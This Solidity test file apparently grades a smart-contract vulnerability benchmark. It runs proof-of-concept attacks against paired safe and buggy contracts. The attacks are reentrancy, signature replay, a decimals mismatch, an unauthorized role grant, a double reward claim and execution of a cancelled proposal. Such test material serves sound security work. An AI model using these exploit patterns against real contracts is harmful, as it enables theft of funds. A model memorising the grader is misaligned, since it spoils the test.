// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {StakePool as H1S} from "../src/safe/H1/StakePool.sol";
import {StakePool as H1B} from "../src/buggy/H1/StakePool.sol";
import {Vouchers as H2S} from "../src/safe/H2/Vouchers.sol";
import {Vouchers as H2B} from "../src/buggy/H2/Vouchers.sol";
import {CollateralDesk as H3S} from "../src/safe/H3/CollateralDesk.sol";
import {CollateralDesk as H3B} from "../src/buggy/H3/CollateralDesk.sol";
import {Treasury as H4S} from "../src/safe/H4/Treasury.sol";
import {Treasury as H4B} from "../src/buggy/H4/Treasury.sol";
import {ShareToken as H5S} from "../src/safe/H5/ShareToken.sol";
import {ShareToken as H5B} from "../src/buggy/H5/ShareToken.sol";
import {Executor as H6S} from "../src/safe/H6/Executor.sol";
import {Executor as H6B} from "../src/buggy/H6/Executor.sol";
import {TokenRegistry as RegS, IFeed as IFeedS} from "../src/safe/H3/TokenRegistry.sol";
import {TokenRegistry as RegB, IFeed as IFeedB} from "../src/buggy/H3/TokenRegistry.sol";

interface Vm {
    function deal(address, uint256) external;
    function prank(address) external;
    function warp(uint256) external;
    function addr(uint256) external returns (address);
    function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32);
}
interface IPool { function stake() external payable; function exit() external; function moveStake(address, uint256) external; function stakeOf(address) external view returns (uint256); }
interface IVouchers { function redeem(uint256, uint256, uint8, bytes32, bytes32) external; function digestFor(address, uint256, uint256) external view returns (bytes32); }
interface IDesk { function deposit(address, uint256) external; function limitOf(address, address) external view returns (uint256); }
interface ITreasury { function grant(bytes32, address) external; function sweep(address) external; function KEEPER() external view returns (bytes32); function has(bytes32, address) external view returns (bool); }
interface IShare { function mint() external payable; function transfer(address, uint256) external returns (bool); function distribute() external payable; function collect() external; }
interface IExec { function propose(address, uint256, bytes calldata, bytes32) external; function cancel(bytes32) external; function execute(address, uint256, bytes calldata, bytes32) external; function idOf(address, uint256, bytes calldata, bytes32) external pure returns (bytes32); }

contract Second { IPool p; constructor(IPool _p) { p = _p; } function out() external { p.exit(); } receive() external payable {} }
contract Mover {
    IPool p; Second public two; bool go = true;
    constructor(IPool _p) payable { p = _p; two = new Second(_p); }
    function run() external { p.stake{value: 1 ether}(); p.exit(); if (p.stakeOf(address(two)) > 0) two.out(); }
    receive() external payable { if (go) { go = false; try p.moveStake(address(two), 1 ether) {} catch {} } }
}
contract Usdc { function decimals() external pure returns (uint8) { return 6; } function transferFrom(address, address, uint256) external pure returns (bool) { return true; } }
contract Feed { function priceOfOne() external pure returns (uint256) { return 1e18; } }

contract HardTruth {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant U = address(0xA11CE); address constant W = address(0xB0B);
    receive() external payable {}

    function h1(IPool p) internal returns (bool) {
        p.stake{value: 5 ether}(); Mover m = new Mover{value: 1 ether}(p); m.run();
        return address(m).balance + address(m.two()).balance > 1 ether;
    }
    function test_H1() public { require(!h1(IPool(address(new H1S(1)))), "safe"); require(h1(IPool(address(new H1B(1)))), "buggy"); }

    function h2(address a) internal returns (bool) {
        IVouchers x = IVouchers(a); vm.deal(U, 0); uint256 d = block.timestamp + 1 days;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xBEEF, x.digestFor(U, 1 ether, d));
        vm.prank(U); x.redeem(1 ether, d, v, r, s); require(U.balance == 1 ether, "first");
        vm.prank(U); try x.redeem(1 ether, d, v, r, s) {} catch {}
        return U.balance == 2 ether;
    }
    function test_H2() public { address k = vm.addr(0xBEEF); require(!h2(address(new H2S{value: 5 ether}(k))), "safe"); require(h2(address(new H2B{value: 5 ether}(k))), "buggy"); }

    function test_H3() public {
        address t = address(new Usdc()); address f = address(new Feed());
        RegS rs = new RegS(); rs.register(t, IFeedS(f)); IDesk a = IDesk(address(new H3S(rs))); a.deposit(t, 1000e6);
        require(a.limitOf(address(this), t) == 750e18, "safe");
        RegB rb = new RegB(); rb.register(t, IFeedB(f)); IDesk b = IDesk(address(new H3B(rb))); b.deposit(t, 1000e6);
        require(b.limitOf(address(this), t) == 750e6, "buggy");
    }

    function h4(address a) internal returns (bool) {
        ITreasury x = ITreasury(a); vm.deal(U, 0); bytes32 k = x.KEEPER();
        vm.prank(U); try x.grant(k, U) {} catch {}
        vm.prank(U); try x.sweep(U) {} catch {}
        return U.balance > 0;
    }
    function test_H4() public { require(!h4(address(new H4S{value: 5 ether}(1 ether))), "safe"); require(h4(address(new H4B{value: 5 ether}(1 ether))), "buggy"); }

    function h5(address a) internal returns (uint256) {
        IShare x = IShare(a); vm.deal(U, 1 ether); vm.deal(W, 0);
        x.mint{value: 9 ether}(); vm.prank(U); x.mint{value: 1 ether}(); x.distribute{value: 10 ether}();
        vm.prank(U); x.transfer(W, 1 ether); vm.prank(U); x.collect(); vm.prank(W); x.collect();
        return U.balance + W.balance;
    }
    function test_H5() public { require(h5(address(new H5S())) == 1 ether, "safe"); require(h5(address(new H5B())) == 2 ether, "buggy"); }

    function h6(address a) internal returns (bool) {
        IExec x = IExec(a); vm.deal(U, 0); x.propose(U, 1 ether, "", 0); x.cancel(x.idOf(U, 1 ether, "", 0));
        vm.warp(block.timestamp + 3 days); try x.execute(U, 1 ether, "", 0) {} catch {}
        return U.balance == 1 ether;
    }
    function test_H6() public { require(!h6(address(new H6S{value: 5 ether}(1 days))), "safe"); require(h6(address(new H6B{value: 5 ether}(1 days))), "buggy"); }
}
